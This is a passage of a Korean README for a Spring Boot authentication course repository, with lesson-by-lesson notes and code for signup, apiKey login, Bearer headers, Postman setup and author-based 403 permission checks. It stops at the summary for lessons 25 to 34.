# p-14181-catchup

스프링부트 인증·인가 강의(1부 API KEY, 2부 HttpOnly 쿠키, 3부 Access Token(JWT), 4부 스프링 시큐리티) **1강 ~ 132강**을 직접 따라 구현한 리포지터리입니다.

- 1~17강: 글 작성 API를 `apiKey`로 인증하는 단계까지
- 18~24강: 회원가입·로그인 API를 만들고, 로그인으로 받은 `apiKey`를 `Authorization` 헤더에 담아 보내는 단계까지
- 25~34강: 글·댓글의 작성/수정/삭제 전부에 인증·인가(권한 체크)를 붙이고, 중복된 인증 코드를 `Rq`로 모으는 단계까지
- 35~52강: 권한 체크를 엔티티로 옮기고 테스트 보강, 내 정보 API, 로그인 시 **HttpOnly 쿠키**로 apiKey 발급, 헤더·쿠키 둘 다로 인증
- 53~59강: 개발용 apiKey 고정(`AppConfig`), 로그아웃(쿠키 삭제), Swagger 문서에서 로그인
- 60~75강: **JWT 액세스 토큰** 도입. 만들고(`Ut.jwt.toString`), 검증하고(`isValid`), 내용 꺼내고(`payload`), 로그인 때 발급해서 인증에 우선 사용
- 76~89강: 토큰만으로 `Member`를 만들어 **DB 조회 0번** 인증, claims에 name 추가, 만료된 accessToken을 apiKey로 **자동 재발급**
- 90~112강: 관리자 API, **스프링 시큐리티** 도입, 비밀번호 BCrypt 암호화, **커스텀 인증 필터**에서 apiKey/JWT 인증과 입구컷
- 113~122강: 필터에서 인증한 결과를 **SecurityContext**에 등록, `ROLE_ADMIN` 부여, 관리자·로그인 체크를 **시큐리티 설정(선언적 인가)**으로 옮기고 컨트롤러와 `Rq.getActor`의 수동 체크 제거
- 123~132강: actor를 **SecurityContext의 Principal에서 복원**, JSON 응답을 **잭슨(`Ut.json`)**으로, `@WithUserDetails`로 테스트 간소화, 쿠키 보안 속성, **시큐리티 CORS** 설정

## 목차

- [초기 세팅](#초기-세팅)
- [실행](#실행)
- [1~17강 요약](#117강-요약)
- [18강: 회원가입](#18강-회원가입)
- [19강: 중복 체크를 서비스로 옮기기](#19강-중복-체크를-서비스로-옮기기)
- [20강: 로그인](#20강-로그인)
- [21~22강: Postman 콜렉션 변수 apiKey](#2122강-postman-콜렉션-변수-apikey)
- [23강: apiKey를 Authorization 헤더로](#23강-apikey를-authorization-헤더로)
- [24강: Postman Authorization 탭](#24강-postman-authorization-탭)
- [18~24강 정리](#1824강-정리)
- [25강: Authorization 헤더가 없을 때](#25강-authorization-헤더가-없을-때)
- [26강: Postman 인증정보 상속](#26강-postman-인증정보-상속)
- [27~28강: 글 수정·삭제 권한 체크](#2728강-글-수정삭제-권한-체크)
- [29~30강: 댓글 인증·권한 체크](#2930강-댓글-인증권한-체크)
- [31~32강: Rq와 @RequestScope](#3132강-rq와-requestscope)
- [33~34강: 인증 로직을 Rq로 모으기](#3334강-인증-로직을-rq로-모으기)
- [25~34강 정리](#2534강-정리)
- [35강: Rq에서 @RequestScope 빼기](#35강-rq에서-requestscope-빼기)
- [36강: 권한 체크를 엔티티로](#36강-권한-체크를-엔티티로)
- [37~39강: 인증·권한 테스트 보강](#3739강-인증권한-테스트-보강)
- [40강: 내 정보 API](#40강-내-정보-api)
- [41~47강: 로컬 스토리지, XSS, 쿠키, HttpOnly](#4147강-로컬-스토리지-xss-쿠키-httponly)
- [48~50강: 로그인 시 apiKey 쿠키 발급](#4850강-로그인-시-apikey-쿠키-발급)
- [51~52강: 쿠키로도 인증, getActor 리팩토링](#5152강-쿠키로도-인증-getactor-리팩토링)
- [35~52강 정리](#3552강-정리)
- [53~54강: 개발용 apiKey를 username으로 고정](#5354강-개발용-apikey를-username으로-고정)
- [55강: 로그아웃](#55강-로그아웃)
- [56~57강: Swagger 문서에서 로그인](#5657강-swagger-문서에서-로그인)
- [58~59강: 쿠키 삭제 리팩토링, 쿠키 만료](#5859강-쿠키-삭제-리팩토링-쿠키-만료)
- [60~63강: 왜 액세스 토큰(JWT)인가](#6063강-왜-액세스-토큰jwt인가)
- [64~66강: JWT 만들기](#6466강-jwt-만들기)
- [67~68강: 회원정보가 담긴 액세스 토큰](#6768강-회원정보가-담긴-액세스-토큰)
- [69~72강: JWT 검증과 payload 꺼내기](#6972강-jwt-검증과-payload-꺼내기)
- [73강: 시크릿 키와 만료기간을 설정파일로](#73강-시크릿-키와-만료기간을-설정파일로)
- [74~75강: 로그인 때 발급, 인증에 우선 사용](#7475강-로그인-때-발급-인증에-우선-사용)
- [53~75강 정리](#5375강-정리)
- [76~80강: JWT 정리, 탈취와 만료, 리프레시 토큰](#7680강-jwt-정리-탈취와-만료-리프레시-토큰)
- [81강: apiKey가 틀려도 accessToken이 맞으면 성공](#81강-apikey가-틀려도-accesstoken이-맞으면-성공)
- [82~84강: 토큰만으로 Member 만들기 (findById 제거)](#8284강-토큰만으로-member-만들기-findbyid-제거)
- [85~87강: 토큰에 name 추가, 내 정보는 DB에서](#8587강-토큰에-name-추가-내-정보는-db에서)
- [88~89강: 만료된 accessToken 자동 재발급](#8889강-만료된-accesstoken-자동-재발급)
- [76~89강 정리](#7689강-정리)
- [90강: 관리자용 회원 다건조회](#90강-관리자용-회원-다건조회)
- [91~92강: 내 정보 응답 간소화, 관리자용 회원 단건조회](#9192강-내-정보-응답-간소화-관리자용-회원-단건조회)
- [93~94강: 관리자 권한 체크, 관리자용 글 통계](#9394강-관리자-권한-체크-관리자용-글-통계)
- [95~99강: 스프링 시큐리티 도입](#9599강-스프링-시큐리티-도입)
- [100~103강: 필터와 시큐리티의 작동 방식](#100103강-필터와-시큐리티의-작동-방식)
- [104강: 비밀번호 암호화](#104강-비밀번호-암호화)
- [105~107강: 커스텀 필터 추가와 실험](#105107강-커스텀-필터-추가와-실험)
- [108~109강: 필터에서 인증정보 얻기, 순환참조](#108109강-필터에서-인증정보-얻기-순환참조)
- [110~112강: 필터에서 인증하고 입구컷](#110112강-필터에서-인증하고-입구컷)
- [90~112강 정리](#90112강-정리)
- [113강: 커스텀 필터를 먼저 작동시키는 이유](#113강-커스텀-필터를-먼저-작동시키는-이유)
- [114강: 인증 성공 사실을 시큐리티에게 알리기](#114강-인증-성공-사실을-시큐리티에게-알리기)
- [115~117강: SecurityUser, 시큐리티가 말하는 인증과 인가](#115117강-securityuser-시큐리티가-말하는-인증과-인가)
- [118~119강: 관리자 권한을 시큐리티로](#118119강-관리자-권한을-시큐리티로)
- [120~121강: 로그인 체크도 시큐리티로](#120121강-로그인-체크도-시큐리티로)
- [122강: Rq.getActor 인증 로직 제거](#122강-rqgetactor-인증-로직-제거)
- [113~122강 정리](#113122강-정리)
- [123~124강: actor를 SecurityContext에서 복원](#123124강-actor를-securitycontext에서-복원)
- [125~127강: JSON 응답을 잭슨으로, Ut.json](#125127강-json-응답을-잭슨으로-utjson)
- [128~129강: @Operation, 안 쓰는 시큐리티 기능 끄기](#128129강-operation-안-쓰는-시큐리티-기능-끄기)
- [130강: @WithUserDetails로 테스트 간소화](#130강-withuserdetails로-테스트-간소화)
- [131~132강: 쿠키 보안 속성, 시큐리티 CORS](#131132강-쿠키-보안-속성-시큐리티-cors)
- [123~132강 정리](#123132강-정리)

---

## 초기 세팅

### 1. 프로젝트 생성

IntelliJ `New Project → Spring Boot`

- Gradle - Kotlin / Java 25 / Spring Boot 최신 버전
- Group `com`, Artifact `back`, Package `com.back`
- Dependencies: **Spring Web, Lombok, Spring Boot DevTools**

### 2. 이전 코드 가져오기

이전 실습 리포의 특정 태그 시점 코드를 이력 없이 파일만 가져옵니다.

    git remote add base <이전 리포 주소>
    git fetch base tag <태그> --no-tags
    git checkout <태그> -- src .gitignore .gitattributes
    git remote remove base
    git tag -d <태그>

- `build.gradle.kts`는 덮어쓰지 않으므로 Spring Boot 최신 버전이 유지됩니다.
- 이전 코드에서 쓰던 의존성만 `build.gradle.kts`에 추가합니다.
  - Spring Data JPA, Validation, H2, H2 Console, springdoc-openapi

## 실행

- `BackApplication` 실행 → `localhost:8080`
- API 문서 → `localhost:8080/swagger-ui/index.html`
- 테스트 → `./gradlew test`

> 엔티티 구조가 바뀐 뒤 실행이 꼬이면 `db_dev.mv.db`를 지우고 다시 실행합니다. (`ddl-auto: update`는 기존 데이터의 빈 칸을 채워주지 않습니다.)

---

## 1~17강 요약

| 강 | 한 일 | 남은 문제 |
|---|---|---|
| 4~5 | `Member` 엔티티 추가, 글·댓글에 작성자(`@ManyToOne`) 연결 | 작성자가 모두 user1 |
| 6~7 | DTO에 `authorId`, `authorName`, `postId` 추가, 테스트 반영 | |
| 9 | 글 작성 시 `username`을 받아 작성자 지정 | 남의 이름으로 글을 쓸 수 있음 (사칭) |
| 10 | `password`도 받아서 비교 | 요청마다 비밀번호가 오감 |
| 11 | `ServiceException` + `@RestControllerAdvice`로 오류 응답 통일 | |
| 14~15 | 회원마다 `apiKey`(UUID) 발급, 글 작성은 `apiKey`로 인증 | **apiKey를 사람이 외울 수 없음** |

17강까지의 마지막 문제 "apiKey를 외울 수 없다"를 18~24강에서 **로그인**으로 해결합니다.
사람은 `username`/`password`만 외우고, 로그인하면 서버가 apiKey를 돌려주며, 클라이언트는 그 키를 저장해 두었다가 요청마다 보냅니다.

---

## 18강: 회원가입

로그인을 만들려면 먼저 회원이 생길 수 있어야 하므로 **회원가입 API**부터 만듭니다.
강의 순서대로 **테스트를 먼저 쓰고(018) → 구현(018-2)** 합니다.

### 커밋: 회원가입 기능 테스트 케이스 추가

| 파일 | 역할 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | `POST /api/v1/members` 호출 시 201, `resultCode`, `msg`, 응답 데이터 검사 |
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | 테스트가 부를 빈 컨트롤러 뼈대 |

- 이 시점에는 구현이 없으므로 테스트가 **실패하는 것이 정상**입니다. (실패하는 테스트 → 구현 → 통과, TDD 흐름)

### 커밋: 회원가입 기능 구현

| 파일 | 역할 |
|---|---|
| `ApiV1MemberController.java` | `join` 메서드 추가 |
| `src/main/java/com/back/domain/member/member/dto/MemberDto.java` | 응답용 회원 DTO (신규) |

```java
public record MemberJoinReqBody(
        @NotBlank @Size(min = 2, max = 30) String username,
        @NotBlank @Size(min = 2, max = 30) String password,
        @NotBlank @Size(min = 2, max = 30) String nickname
) {}

@PostMapping
@Transactional
public RsData<MemberDto> join(@RequestBody @Valid MemberJoinReqBody reqBody) {
    Member member = memberService.join(reqBody.username(), reqBody.password(), reqBody.nickname());

    return new RsData<>(
            "201-1",
            "%s님 환영합니다. 회원가입이 완료되었습니다.".formatted(member.getName()),
            new MemberDto(member)
    );
}
```

- **`MemberJoinReqBody`**: 요청 바디(JSON)를 받는 record. `@NotBlank`, `@Size`로 빈 값과 길이를 검사합니다.
- **`@Valid`**: 바디 검사를 실행시키는 스위치. 실패하면 `MethodArgumentNotValidException` → 전역 예외 처리기가 400으로 응답합니다.
- **`201-1`**: 새로 만들어졌다(Created)는 뜻. `RsData`가 앞자리 `201`을 HTTP 상태 코드로 씁니다.
- **응답에 `Member`가 아니라 `MemberDto`를 넣는 이유**: 엔티티를 그대로 내보내면 `password`, `apiKey`까지 JSON으로 나갑니다. DTO에는 `id`, `createDate`, `modifyDate`, `name`만 담습니다. (최소 노출 원칙, 6강 PostDto와 같은 이유)

```java
public record MemberDto(int id, LocalDateTime createDate, LocalDateTime modifyDate, String name) {
    public MemberDto(Member member) {
        this(member.getId(), member.getCreateDate(), member.getModifyDate(), member.getName());
    }
}
```

18강 구현에서는 **이미 있는 아이디인지(중복) 검사를 컨트롤러에서** 했습니다. 이 위치가 19강의 리팩토링 대상입니다.

---

## 19강: 중복 체크를 서비스로 옮기기

### 커밋: username 중복 체크 로직을 서비스로 이동

| 파일 | 변경 |
|---|---|
| `ApiV1MemberController.java` | 중복 체크 코드 삭제 |
| `src/main/java/com/back/domain/member/member/service/MemberService.java` | `join` 안에 중복 체크 추가, `ServiceException` import 추가 |

```java
// MemberService
public Member join(String username, String password, String nickname) {
    findByUsername(username)
            .ifPresent(_ -> {
                throw new ServiceException("409-1", "이미 존재하는 아이디입니다.");
            });

    Member member = new Member(username, password, nickname);
    return memberRepository.save(member);
}
```

- **왜 옮기나**: "같은 아이디로 두 번 가입하면 안 된다"는 **업무 규칙**입니다. 컨트롤러에 두면 API 요청으로 가입할 때만 검사하고, `BaseInitData`처럼 서비스를 직접 부르는 곳에서는 검사가 빠집니다. 서비스에 두면 **어디서 가입하든 항상 검사**됩니다.
- **`ifPresent(_ -> { throw ... })`**: `Optional`에 값이 있으면(이미 회원이 있으면) 예외를 던집니다. `_`는 "이 값은 안 쓴다"는 뜻입니다.
- **`409-1`**: 409 Conflict, 이미 있는 자원과 충돌한다는 의미입니다.
- 동작은 그대로이고 위치만 바뀌었으므로 테스트를 고치지 않아도 통과합니다. 이것이 리팩토링입니다.

---

## 20강: 로그인

### 커밋: 로그인 기능 테스트 케이스 추가

- `ApiV1MemberControllerTest`에 `t2`(로그인) 추가: `POST /api/v1/members/login`에 `username`/`password`를 보내면 200, 회원 정보와 `apiKey`가 오는지 검사합니다.
- 이번에도 구현 전이라 실패하는 것이 정상입니다.

### 커밋: 로그인 기능 구현

```java
public record MemberLoginReqBody(
        @NotBlank @Size(min = 2, max = 30) String username,
        @NotBlank @Size(min = 2, max = 30) String password
) {}

public record MemberLoginResBody(MemberDto item, String apiKey) {}

@PostMapping("/login")
@Transactional(readOnly = true)
public RsData<MemberLoginResBody> login(@RequestBody @Valid MemberLoginReqBody reqBody) {
    Member member = memberService.findByUsername(reqBody.username())
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 아이디입니다."));

    if (!member.getPassword().equals(reqBody.password()))
        throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");

    return new RsData<>(
            "200-1",
            "%s님 환영합니다.".formatted(member.getName()),
            new MemberLoginResBody(new MemberDto(member), member.getApiKey())
    );
}
```

| 단계 | 코드 | 실패 시 |
|---|---|---|
| 1. 아이디로 회원 찾기 | `findByUsername(...).orElseThrow(...)` | `401-1` 존재하지 않는 아이디 |
| 2. 비밀번호 비교 | `getPassword().equals(...)` | `401-2` 비밀번호 불일치 |
| 3. apiKey 돌려주기 | `MemberLoginResBody(item, apiKey)` | |

- **로그인 = 신분증 발급**: username/password가 맞으면 그 회원의 `apiKey`를 돌려줍니다. 이후 요청은 이 키로 "나는 누구다"를 증명합니다.
- **`MemberDto`에는 apiKey를 안 넣고 `MemberLoginResBody`에만 넣는 이유**: `MemberDto`는 다른 응답에도 쓰입니다. apiKey는 **본인이 로그인했을 때만** 받아야 하므로 로그인 응답에만 따로 담습니다.
- **`@Transactional(readOnly = true)`**: 조회만 하므로 읽기 전용 트랜잭션. 변경 감지를 생략해서 조금 더 가볍습니다.
- 응답 JSON 예:

```json
{
  "resultCode": "200-1",
  "msg": "유저1님 환영합니다.",
  "data": {
    "item": { "id": 3, "createDate": "...", "modifyDate": "...", "name": "유저1" },
    "apiKey": "99e1edc6-...."
  }
}
```

---

## 21~22강: Postman 콜렉션 변수 apiKey

코드 변경이 없는 강의라 커밋하지 않았습니다.

### 21강: 콜렉션 변수 만들기

1. 콜렉션 선택 → **Variables** 탭 → 변수 `apiKey` 추가
2. 요청 URL에 `?apiKey={{apiKey}}` 를 붙여서 사용

- 이 단계에서는 다른 회원으로 바꾸려면 **로그인 요청 → 응답의 apiKey 복사 → 변수에 직접 붙여넣기**를 해야 합니다.

### 22강: 로그인할 때마다 자동 갱신

로그인 요청 → **Scripts → Post-response** 에 아래 스크립트를 넣습니다.

```js
// 200(OK)이 아니면 바로 종료
if (pm.response.code !== 200) {
    console.log(`응답 코드가 200이 아님: ${pm.response.code}`);
    return;
}

// 200일 때만 apiKey 추출
const apiKey = pm.response.json()?.data?.apiKey;
if (!apiKey) {
    console.warn("apiKey가 응답에 없습니다.");
    return;
}

// 콜렉션 변수 저장
pm.collectionVariables.set("apiKey", apiKey);
console.log(`apiKey 교체 : ${apiKey}`);
```

- `pm.response.json()?.data?.apiKey`: 20강 로그인 응답의 `data.apiKey` 위치를 꺼냅니다. `?.`는 중간이 비어 있으면 에러 대신 `undefined`를 돌려줍니다.
- 이제 **어떤 회원으로 로그인하느냐**만 바꾸면, 이후 글 작성은 그 회원으로 됩니다.

---

## 23강: apiKey를 Authorization 헤더로

### 커밋: 글 작성 시 apiKey를 Authorization 헤더로 받도록 변경

인증 정보는 URL 파라미터(`?apiKey=...`)가 아니라 **HTTP 헤더의 `Authorization`** 에 담는 것이 일반적입니다.

```java
public RsData<PostDto> write(
        @RequestBody @Valid PostWriteReqBody reqBody,
        @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization  // apiKey 파라미터 → Authorization 헤더
) {
    String apiKey = authorization.replace("Bearer ", "");  // "Bearer xxx" 에서 xxx만 꺼냄
    Member actor = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));
    ...
}
```

테스트도 URL 대신 헤더로 보냅니다.

```java
post("/api/v1/posts")
        .header("Authorization", "Bearer " + actorApiKey)
```

| 개념 | 설명 |
|---|---|
| HTTP 헤더 | 요청·응답에 붙는 **키-값 묶음**(일종의 해시맵). 이름은 대소문자를 구분하지 않음. 예: `Content-Type: application/json` |
| 헤더에 담는 것들 | 인증(`Authorization`, `Cookie`), 콘텐츠(`Content-Type`), 캐싱(`Cache-Control`), 클라이언트 정보(`User-Agent`) 등 |
| `@RequestHeader("이름")` | 지정한 헤더 값을 컨트롤러 매개변수로 받음. `required = false`, `defaultValue` 설정 가능 |
| `Bearer` | "소지자". 이 토큰을 **가진 사람이면 누구든** 접근할 수 있다는 뜻. 현금처럼 주운 사람도 쓸 수 있으므로 키 관리가 중요 |

- **왜 URL이 아니라 헤더인가**: URL은 브라우저 기록, 서버 접근 로그 등에 그대로 남습니다. 인증 정보는 헤더에 담는 것이 표준 관례이고, 클라이언트 라이브러리·Postman도 이 방식을 기본으로 지원합니다.

---

## 24강: Postman Authorization 탭

코드 변경이 없는 강의라 커밋하지 않았습니다.

1. 요청의 **Headers** 탭에 직접 넣었던 `Authorization` 값을 지웁니다.
2. 콜렉션(또는 요청)의 **Authorization** 탭 → Auth Type **Bearer Token** 선택
3. Token 칸에 `{{apiKey}}` 입력
4. 각 요청은 Authorization 탭에서 **Inherit auth from parent**(부모 설정 상속)로 둡니다.

- Postman이 자동으로 `Authorization: Bearer {{apiKey}}` 헤더를 만들어 줍니다.
- 22강 스크립트와 합치면 **로그인만 하면 이후 모든 요청이 그 회원으로 인증**됩니다.

---

## 18~24강 정리

| 문제 | 해결 |
|---|---|
| apiKey를 사람이 외울 수 없다 | 18~20강: 회원가입·로그인 API, 로그인 응답으로 apiKey 발급 |
| 중복 체크가 컨트롤러에만 있다 | 19강: 업무 규칙은 서비스로 |
| Postman에서 apiKey를 매번 복사해야 한다 | 21~22강: 콜렉션 변수 + Post-response 스크립트 |
| 인증 정보가 URL에 노출된다 | 23~24강: `Authorization: Bearer` 헤더 |

| 메서드 | URL | 설명 | 인증 |
|---|---|---|---|
| POST | `/api/v1/members` | 회원가입 | 없음 |
| POST | `/api/v1/members/login` | 로그인, apiKey 발급 | 없음 |
| POST | `/api/v1/posts` | 글 작성 | `Authorization: Bearer {apiKey}` |

---

## 25강: Authorization 헤더가 없을 때

### 커밋: Authorization 헤더 누락 시 MissingRequestHeaderException 처리

`@RequestHeader("Authorization")`는 기본값이 **필수(required = true)** 입니다. 헤더가 아예 없으면 컨트롤러에 들어가기 전에 스프링이 `MissingRequestHeaderException`을 던지고, 처리하지 않으면 응답 형식이 우리 `RsData`와 달라집니다.

`GlobalExceptionHandler`에 처리기를 추가합니다.

```java
@ExceptionHandler(MissingRequestHeaderException.class)
public ResponseEntity<RsData<Void>> handle(MissingRequestHeaderException ex) {
    return new ResponseEntity<>(
            new RsData<>(
                    "400-1",
                    "%s-%s-%s".formatted(
                            ex.getHeaderName(),        // 빠진 헤더 이름: Authorization
                            "NotBlank",
                            ex.getLocalizedMessage()
                    )
            ),
            BAD_REQUEST
    );
}
```

| 상황 | 던져지는 예외 | 응답 |
|---|---|---|
| 헤더 자체가 없음 | `MissingRequestHeaderException` | **400-1** (25강에서 추가) |
| 헤더는 있는데 짧음/빔 | `ConstraintViolationException` (`@NotBlank`, `@Size`) | 400-1 (9강 처리기) |
| 헤더는 맞는데 없는 apiKey | `ServiceException` | 401-1 |

- 메시지 형식 `필드-규칙-메시지`는 9강의 검증 오류 메시지 형식과 맞춘 것입니다.

---

## 26강: Postman 인증정보 상속

코드 변경이 없는 강의라 커밋하지 않았습니다.

1. 각 요청 → **Authorization** 탭 → Auth Type **Inherit auth from parent**
2. 콜렉션 → **Authorization** 탭 → Auth Type **Bearer Token**, Token `{{apiKey}}`

이렇게 하면 콜렉션에 한 번만 설정해도 모든 요청에 적용됩니다.

| 수준 | 동작 | 우선순위 |
|---|---|---|
| 요청 | 폴더 설정을 상속, 필요하면 개별 설정 | 가장 높음 |
| 폴더 | 콜렉션 설정을 상속, 필요하면 개별 설정 | 중간 |
| 콜렉션 | 전체 요청의 공통 설정 | 가장 낮음 |

- 가까운 쪽(요청)이 이깁니다. 특정 폴더나 요청만 다른 토큰을 쓰고 싶으면 그 수준에서 따로 설정합니다.

---

## 27~28강: 글 수정·삭제 권한 체크

**인증과 인가의 차이**

| 구분 | 질문 | 실패 시 |
|---|---|---|
| 인증 (Authentication) | 너 **누구**야? (apiKey로 신원 확인) | **401** Unauthorized |
| 인가 (Authorization) | 너 이거 **해도 돼**? (권한 체크) | **403** Forbidden |

- 예: "로그인은 했지만(인증 O) 남의 글을 수정하려 함(인가 X)" → 403

### 커밋: 글 수정 시 인증 및 작성자 권한 체크 추가 (27강)

```java
public RsData<Void> modify(
        @PathVariable int id,
        @RequestBody @Valid PostModifyReqBody reqBody,
        @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization  // 헤더 추가
) {
    String apiKey = authorization.replace("Bearer ", "");
    Member actor = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));  // 인증

    Post post = postService.findById(id).get();

    if (!actor.equals(post.getAuthor()))
        throw new ServiceException("403-1", "글 수정 권한이 없습니다.");  // 인가
    ...
}
```

`actor.equals(post.getAuthor())`가 제대로 동작하도록 `BaseEntity.equals()`도 고쳤습니다.

```java
@Override
public boolean equals(Object o) {
    if (!(o instanceof BaseEntity that)) return false;   // getClass() != o.getClass() → instanceof
    return getId() == that.getId();                      // id → getId()
}

@Override
public int hashCode() {
    return Objects.hashCode(getId());                    // id → getId()
}
```

- **왜 고쳐야 하나**: `post.getAuthor()`는 `LAZY`라서 진짜 `Member`가 아니라 **Hibernate 프록시**(`Member$HibernateProxy...`)가 들어 있습니다.
  - `getClass()` 비교: `Member` vs `Member$HibernateProxy` → **다르다고 판단**해서 본인인데도 403이 나옵니다.
  - `instanceof` 비교: 프록시는 `Member`를 상속하므로 통과합니다.
  - `that.id` 직접 접근: 프록시 객체의 필드는 비어 있을 수 있습니다. `getId()`를 호출해야 프록시가 실제 값을 돌려줍니다.
- 테스트도 "그 글의 작성자의 apiKey"를 헤더에 넣도록 바뀌었습니다.

```java
Post post = postService.findById(id).get();
Member actor = post.getAuthor();
String actorApiKey = actor.getApiKey();
...
.header("Authorization", "Bearer " + actorApiKey)
```

### 커밋: 글 삭제 시 작성자 권한 체크 추가 (28강)

수정과 같은 구조입니다. `delete`에 `Authorization` 헤더를 받고, 인증 → 글 조회 → 작성자 비교(403-1) 순서로 검사합니다.

---

## 29~30강: 댓글 인증·권한 체크

### 커밋: 댓글 작성 시 인증된 회원을 작성자로 등록 (29강)

5강부터 임시로 쓰던 `findByUsername("user1")`를 드디어 없앱니다.

```java
public RsData<PostCommentDto> write(
        @PathVariable int postId,
        @Valid @RequestBody PostCommentWriteReqBody reqBody,
        @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
) {
    String apiKey = authorization.replace("Bearer ", "");
    Member actor = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));  // user1 고정 → 로그인한 회원
    ...
}
```

- 댓글 작성은 **누구나** 할 수 있으므로 인증만 하고 인가(작성자 비교)는 없습니다.

### 커밋: 댓글 수정, 삭제 시 작성자 권한 체크 추가 (30강)

글 수정·삭제와 같은 패턴입니다. 비교 대상만 `post.getAuthor()` → `postComment.getAuthor()`입니다.

```java
if (!actor.equals(postComment.getAuthor()))
    throw new ServiceException("403-1", "댓글 수정 권한이 없습니다.");   // 삭제는 "댓글 삭제 권한이 없습니다."
```

이 시점의 문제: 컨트롤러 메서드 **6군데**(글 작성·수정·삭제, 댓글 작성·수정·삭제)에 아래 3줄이 똑같이 복사되어 있습니다.

```java
@NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
String apiKey = authorization.replace("Bearer ", "");
Member actor = memberService.findByApiKey(apiKey).orElseThrow(...);
```

→ 31~33강에서 이 중복을 `Rq`로 모읍니다.

---

## 31~32강: Rq와 @RequestScope

### 커밋: 요청 범위 빈 Rq 추가 (31강)

```java
@Component
@RequestScope
public class Rq {
    public Member getActor() {
        return null;   // 31강에서는 뼈대만
    }
}
```

`ApiV1PostController`에 `private final Rq rq;`를 넣고 `System.out.println`으로 `memberService`와 `rq`를 출력해 봅니다.

**빈 스코프 비교** (위로 갈수록 오래 삶)

| 스코프 | 인스턴스 생성 시점 |
|---|---|
| Singleton (기본값) | 애플리케이션 전체에 1개 |
| Application | ServletContext 범위에 1개 |
| Session | HTTP 세션마다 |
| **Request** | **HTTP 요청마다** |
| Prototype | 빈을 요청할 때마다 |

| 구분 | RequestScope 빈 (`Rq`) | Singleton 빈 (`MemberService`) |
|---|---|---|
| 생명주기 | 요청 시작 → 생성, 요청 끝 → 소멸 | 앱 시작 → 생성, 앱 종료 → 소멸 |
| 상태 | 요청별로 독립 (예: 현재 로그인한 회원) | 모든 요청이 공유 |
| 스레드 안전성 | 요청마다 따로라 안전 | 동시 접근 주의 |

- **왜 Request 스코프인가**: "지금 요청한 사람이 누구인지"는 요청마다 다릅니다. 싱글톤에 담으면 다른 사람 요청과 섞입니다.

### 커밋: Rq 확인용 출력 코드 제거 (32강)

31강에서 넣은 확인용 `System.out.println`과 `rq` 필드를 다시 뺍니다.

**핵심: 컨트롤러는 싱글톤인데, 요청마다 바뀌는 `rq`를 어떻게 필드로 들고 있나?**

컨트롤러 필드에 들어가는 것은 실제 `Rq`가 아니라 **프록시(RqProxy)** 입니다. 프록시는 "지금 요청의 실제 Rq"에게 호출을 넘겨줍니다.

```
요청 1
  Controller → RqProxy → Rq 인스턴스 1   (객체 생성, 메서드 호출)
  Controller → RqProxy → Rq 인스턴스 1   (이번에는 메서드 호출만, 새로 안 만듦)
  요청 끝                              (인스턴스 1 소멸)

요청 2
  Controller → RqProxy → Rq 인스턴스 2   (객체 생성, 메서드 호출)
  요청 끝                              (인스턴스 2 소멸)
```

- 한 요청 안에서 `rq`를 여러 번 써도 **객체는 하나**입니다.
- 브라우저에서 F5를 두 번 누르면 요청이 2개이므로 `Rq`도 2개 생깁니다.

---

## 33~34강: 인증 로직을 Rq로 모으기

### 커밋: 컨트롤러의 중복 인증 로직을 Rq로 이동 (33강)

```java
@Component
@RequestScope
@RequiredArgsConstructor
public class Rq {
    private final MemberService memberService;
    private final HttpServletRequest req;          // 지금 요청 객체 (헤더를 직접 읽음)

    public Member getActor() {
        String headerAuthorization = req.getHeader("Authorization");

        if (headerAuthorization == null || headerAuthorization.isBlank())
            throw new ServiceException("401-1", "Authorization 헤더가 존재하지 않습니다.");

        if (!headerAuthorization.startsWith("Bearer "))
            throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");

        String apiKey = headerAuthorization.substring("Bearer ".length()).trim();

        return memberService
                .findByApiKey(apiKey)
                .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
    }
}
```

컨트롤러는 이렇게 짧아집니다.

```java
// 전
public RsData<Void> delete(
        @PathVariable int id,
        @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
) {
    String apiKey = authorization.replace("Bearer ", "");
    Member actor = memberService.findByApiKey(apiKey).orElseThrow(...);

// 후
public RsData<Void> delete(@PathVariable int id) {
    Member actor = rq.getActor();
```

| 변경 | 내용 |
|---|---|
| 컨트롤러 필드 | `MemberService memberService` → `Rq rq` |
| 메서드 매개변수 | `@RequestHeader("Authorization") String authorization` 삭제 |
| 인증 2줄 | `rq.getActor()` 한 줄 |
| 헤더 검사 | `@NotBlank`/`@Size` 대신 `Rq`에서 직접 검사 (없음 401-1, 형식 오류 401-2, 없는 키 401-3) |

- `replace("Bearer ", "")` 대신 `startsWith` + `substring`을 쓰므로 `Bearer`가 빠진 잘못된 헤더도 걸러냅니다.
- 인증 방식이 바뀌어도(예: 나중에 JWT, 쿠키) **`Rq` 한 곳만 고치면** 모든 컨트롤러에 적용됩니다.

### 34강: Rq의 역할 (커밋 없음)

코드 변경이 없는 강의라 커밋하지 않았습니다.

- `Rq`는 **컨트롤러 수준에서 생기는 중복 코드를 모아 두는 곳**입니다. 헤더 읽기, 현재 회원 찾기처럼 "요청"에 관한 일을 맡습니다.
- 업무 규칙(중복 아이디 검사 등)은 19강처럼 **서비스**에 둡니다. `Rq`는 서비스를 대신하지 않습니다.

---

## 25~34강 정리

| 문제 | 해결 |
|---|---|
| 헤더가 없으면 응답 형식이 깨진다 | 25강: `MissingRequestHeaderException` 처리 |
| 콜렉션·요청마다 토큰을 따로 넣어야 한다 | 26강: Postman 인증정보 상속 |
| 남의 글·댓글을 수정·삭제할 수 있다 | 27~30강: 작성자 비교(인가), 실패 시 403 |
